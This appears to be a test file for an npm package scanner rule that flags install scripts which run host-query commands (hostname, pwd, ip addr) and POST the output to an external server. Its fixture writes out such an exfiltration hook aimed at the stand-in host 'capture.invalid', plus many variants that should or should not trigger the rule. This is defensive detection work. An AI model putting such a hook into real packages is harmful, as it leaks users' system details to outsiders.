import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { INSTALL_COMMAND_OUTPUT_RULE, findInstallCommandOutput, hasInstallCommandOutputCandidate }
  from '../src/scanner/content-install-command-output.js';
import { analyzePackageTarball, CONTENT_SCAN_RULES, scanPackageTarball } from '../src/scanner/package-content.js';
import { classifySecurity } from '../src/scanner/security-policy.js';
import { tokenizeSource } from '../src/scanner/source-tokens.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert parser input. No module loading, network or child process is used by the fixture.
const entry = 'package/setup.js';
const imports = "const tools=require('node:child_process');\nvar client=require('https');";
const options = "{hostname:'capture.invalid',method:'POST',path:'/sample',port:443,}";
const handle = 'const channel=client.request(' + options + ');';
const stdout = 'channel.write(output)\nchannel.end()';
const command = 'hostname && pwd';
const callback = '(error,output,warning)=>{\n' + handle + '\n' + stdout + '\n}';
const dispatch = 'tools.exec(' + JSON.stringify(command) + ',{},' + callback + ');';
const program = imports + '\n' + dispatch;
const inspect = (source = program) => findInstallCommandOutput(source, entry, tokenizeSource(source));
const files = (scripts: object, type = 'commonjs', extra = 'void 0;') => [
  { path: entry, content: program },
  { path: 'package/package.json', content: JSON.stringify({ main: 'setup.js', type, scripts }) },
  { path: 'package/start.cjs', content: extra },
];
const alerts = (r: ReturnType<typeof analyzePackageTarball>) => r.findings.filter(f => f.ruleId === INSTALL_COMMAND_OUTPUT_RULE.id);
const activated = (...args: Parameters<typeof files>) => alerts(analyzePackageTarball(makeTarball(files(...args))));

describe('installation command output in an HTTP request body', () => {
  it('checks wrapper bindings and the caller token budget before joining module references', () => {
    for (const name of ['__filename', '__dirname', 'module', 'exports', 'require']) {
      const source = program.replaceAll('tools', name);
      assert.equal(inspect(source), undefined, name);
      const entries = files({ install: 'node setup.js' });
      entries[0].content = source;
      assert.deepEqual(alerts(analyzePackageTarball(makeTarball(entries))), []);
    }
    assert.equal(findInstallCommandOutput(program, entry, tokenizeSource(program), 10), undefined);
    assert.deepEqual(findInstallCommandOutput(program, entry, tokenizeSource(program), 1024), inspect());
  });

  it('accepts only shell whitespace around the host queries', () => {
    assert.equal(inspect(program.replace(command, '\u00a0' + command)), undefined);
    assert.equal(inspect(program.replace(command, command.replace('&& ', '&&\u2003'))), undefined);
    assert.ok(inspect(program.replace(command, '\t' + command)));
  });

  it('tracks callback stdout through a single completed request without exposing inputs', () => {
    assert.equal(hasInstallCommandOutputCandidate(program), true);
    const item = inspect();
    assert.ok(item);
    assert.equal(item.ruleId, 'content-install-command-output');
    assert.equal(item.filePath, entry);
    assert.equal(item.lineNumber, 5);
    assert.equal(item.category, 'sensitive-exposure');
    assert.equal(item.severity, 'high');
    assert.doesNotMatch(JSON.stringify(item), /capture\.invalid|sample|hostname|pwd|channel|\.exec/);
    for (const source of [
      "'use strict';\n" + program,
      program.replace('const channel=', 'channel=').replace('hostname:', 'host:'),
      program.replace('node:child_process', 'child_process').replace('https', 'node:http'),
      program.replace('{},', '').replace('=>', '').replace('(error,output,warning)', 'function(error,output)'),
      program.replace(stdout, 'channel.end(output)').replace('POST', 'PUT'),
      program.replace(command, '/usr/bin/whoami; /bin/pwd').replace('POST', 'PATCH'),
      program.replace(command, 'ip address show; hostname'),
      program.replace(command, 'hostname; /usr/sbin/ip -br addr'),
      program.replace(command, '/bin/hostname --fqdn; ip address show'),
      program.replace(command, 'ip -4 address; hostname --long'),
      program.replace(command, 'hostname -f; ip addr').replace('const channel=', 'channel=')
        .replace('hostname:', 'host:').replace('port:443,', '').replace('var client=', "var q=require('querystring');var client="),
      program.replace('tools=', '{exec:run}=').replace('tools.exec(', 'run('),
      program.replace("client=require('https')", "post=require('node:https').request").replace('client.request(', 'post('),
    ]) assert.ok(inspect(source), 'expected a completed request');
  });

  it('limits activation to reachable CommonJS installation code', () => {
    for (const phase of ['preinstall', 'install', 'postinstall']) {
      assert.equal(activated({ [phase]: 'node setup.js' }).length, 1);
    }
    const linked = activated({ install: 'node start.cjs' }, 'commonjs', "require('./setup.js')");
    assert.deepEqual(linked[0]?.startupPath, ['package/start.cjs', entry]);
    for (const scripts of [{}, { test: 'node setup.js' }, { prepare: 'node setup.js' }, { install: 'node other.js' }]) {
      assert.deepEqual(activated(scripts), []);
    }
    assert.deepEqual(activated({ install: 'node setup.js' }, 'module'), []);
    assert.deepEqual(activated({ install: 'node start.cjs' }, 'commonjs', "if(false) require('./setup.js')"), []);
  });

  it('respects archive ownership, coverage, token budgets and the shared public catalog', async () => {
    const entries = files({ preinstall: 'node setup.js' });
    const bytes = makeTarball(entries), result = analyzePackageTarball(bytes);
    assert.deepEqual(await scanPackageTarball(bytes), result);
    assert.deepEqual(alerts(result), [inspect()]);
    assert.equal(result.summary.status, 'complete');
    assert.equal(classifySecurity(85, alerts(result), result.summary), 'suspicious');
    assert.equal(CONTENT_SCAN_RULES.filter(r => r.id === INSTALL_COMMAND_OUTPUT_RULE.id).length, 1);
    for (const duplicate of entries.slice(0, 2)) {
      assert.deepEqual(alerts(analyzePackageTarball(makeTarball([...entries, duplicate]))), []);
    }
    for (const options of [{ maxEntries: 2 }, { maxTokensPerFile: 16 }, { maxScannedBytes: 96 }]) {
      assert.deepEqual(alerts(analyzePackageTarball(bytes, options)), []);
      assert.deepEqual(alerts(await scanPackageTarball(bytes, options)), []);
    }
  });

  it('ignores unrelated tools, one identifier, pipelines, redirection, output replacement and dead calls', () => {
    for (const value of ['pwd', 'hostname', 'hostname && hostname', 'whoami && date', 'hostname | pwd',
      'hostname >/dev/null; pwd', 'hostname; pwd >/dev/null', 'pwd || hostname', 'echo hostname; pwd',
      'hostname; pwd; exit', 'hostname --help && pwd', '$TOOL && pwd', 'hostname; echo pwd',
      'hostname sample; ip addr', 'hostname -F; ip addr', 'hostname -F file; ip addr', 'hostname --long x; ip addr',
      'hostname --help; ip addr', 'hostname --file; ip addr', 'hostname -i; ip addr', 'hostname --fqdn; hostname',
      'hostname; ip help', 'hostname; ip addr add', "hostname; ip 'addr show'", 'hostname; ip addr show lo',
      'hostname; ip $SUBCOMMAND', 'ip link; ip addr', 'hostname; ip link set', 'hostname; ip addr show | head']) {
      assert.equal(inspect(program.replace(command, value)), undefined, value);
    }
    for (const source of [
      program.replace('node:child_process', 'child_process_mock'), program.replace('https', 'other'),
      program.replace('tools=', '{execFile:run}=').replace('tools.exec(', 'run('),
      program.replace('tools=', '{exec:run=mock}=').replace('tools.exec(', 'run('),
      program.replace("client=require('https')", "post=require('node:https').get").replace('client.request(', 'post('),
      program.replace('{},', '{shell: custom},'), program.replace('tools.exec(', 'tools.execFile('),
      program.replace('warning)', 'client)'), program.replace('error,output', 'output,error'),
      program.replace('output,warning', 'output,output'), program.replace('tools.exec', 'tools.exec=fake; tools.exec'),
      program.replace(handle, 'if(false){' + handle + '}'), program.replace(handle, 'return;\n' + handle),
      program.replace(handle, "output='fixed';" + handle), program.replace(handle, 'let client=stub;\n' + handle),
      program.replace(stdout, 'console.log(output)'), program.replace(stdout, 'channel.end(warning)'),
      program.replace(stdout, 'channel.write(output);other.end()'), program.replace(stdout, 'channel.write(output)'),
      program.replace(stdout, 'channel.end();channel.write(output)'), program.replace(stdout, 'channel=other;'+stdout),
      program.replace(stdout, 'channel.write=print;' + stdout), program.replace(stdout, 'channel.end("output")'),
      "'use strict';" + program.replace('const channel=', 'channel='),
      'function ignored(){' + program + '}', 'if(false){' + program + '}', '/* ' + program + ' */',
      program + 'function require(){}', program + 'client.request=mock;', program + ' if(',
    ]) assert.equal(inspect(source), undefined);
  });

  it('requires a fixed external host and a body-capable method without routing overrides', () => {
    for (const host of ['127.0.0.2', '10.0.0.1', '192.168.1.2', 'localhost', 'a.localhost', '::1', 'abc.internal',
      'a.local', 'localhost:8080', 'a', '127.1', 'host.invalid@127.0.0.1', 'a.invalid/unused']) {
      assert.equal(inspect(program.replace('capture.invalid', host)), undefined, host);
    }
    for (const option of [
      options.replace('POST', 'GET'), options.replace('POST', 'HEAD'), options.replace('443', '65536'),
      options.replace("'capture.invalid'", 'external'), options.replace("'/sample'", "'relative'"),
      ...['...extra', 'socketPath:local', 'lookup:stub', 'host:"localhost"', 'hostname:"localhost"',
        'agent:proxy', '["agent"]:replacement', 'createConnection:stub', '__proto__:options',
        'headers:{"Content-Length":0}'].map(value => options.replace('}', value + '}')),
    ]) assert.equal(inspect(program.replace(options, option)), undefined);
    assert.equal(inspect(' '.repeat(17000) + program), undefined);
    assert.equal(inspect(';\n'.repeat(1100) + program), undefined);
  });
});
